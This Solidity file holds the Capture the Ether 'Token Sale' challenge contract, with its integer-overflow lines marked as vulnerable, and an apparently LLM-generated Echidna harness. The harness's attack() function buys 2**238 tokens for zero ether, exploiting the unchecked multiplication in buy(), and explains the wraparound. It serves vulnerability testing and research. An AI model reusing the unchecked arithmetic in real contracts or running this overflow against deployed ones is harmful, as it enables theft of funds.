/*
 * @source: https://smartcontractsecurity.github.io/SWC-registry/docs/SWC-101 // https://capturetheether.com/challenges/math/token-sale/
 * @author: Steve Marx
 * @vulnerable_at_lines: 23,25,33
 */

pragma solidity ^0.4.21;

contract TokenSaleChallenge {
    mapping(address => uint256) public balanceOf;
    uint256 constant PRICE_PER_TOKEN = 1 ether;

    function TokenSaleChallenge(address _player) public payable {
        require(msg.value == 1 ether);
    }

    function isComplete() public view returns (bool) {
        return address(this).balance < 1 ether;
    }

    function buy(uint256 numTokens) public payable {
        // <yes> <report> ARITHMETIC
        require(msg.value == numTokens * PRICE_PER_TOKEN);
        // <yes> <report> ARITHMETIC
        balanceOf[msg.sender] += numTokens;
    }

    function sell(uint256 numTokens) public {
        require(balanceOf[msg.sender] >= numTokens);

        balanceOf[msg.sender] -= numTokens;
        // <yes> <report> ARITHMETIC
        msg.sender.transfer(numTokens * PRICE_PER_TOKEN);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
// [pragma removed -- file already declares one]

contract Deployer {
    TokenSaleChallenge public target;
    constructor(address player) public payable {
        target = (new TokenSaleChallenge).value(1 ether)(player);
    }
}

contract EchidnaHarness {
    TokenSaleChallenge public target;

    constructor() public payable {
        require(msg.value >= 1 ether, "SETUP: need 1 ether funding from echidna");
        Deployer d = (new Deployer).value(1 ether)(address(this));
        target = d.target();
        // Prove the target really holds the seed funds and harness starts empty.
        require(address(target).balance == 1 ether, "SETUP: target not funded");
        require(target.balanceOf(address(this)) == 0, "SETUP: harness already has tokens");
    }

    function attack() public {
        // Overflow boundary: 2**238 * 1 ether (=10**18 = 2**18 * 5**18) wraps
        // exactly to 0 mod 2**256, so msg.value == numTokens * PRICE_PER_TOKEN
        // holds for msg.value = 0, letting us "buy" an astronomical number of
        // tokens for free.
        uint256 numTokens = 2 ** 238;

        uint256 before = target.balanceOf(address(this));

        target.buy.value(0)(numTokens);

        uint256 afterBal = target.balanceOf(address(this));

        // If the contract were safe (overflow-checked), this call would revert
        // (require would fail for any real msg.value) and this line would never
        // execute for a wrapped-free-buy. Since it's vulnerable, the call
        // succeeds and balance jumps by numTokens paid with 0 ether -> assert fails.
        assert(afterBal == before);
    }
}
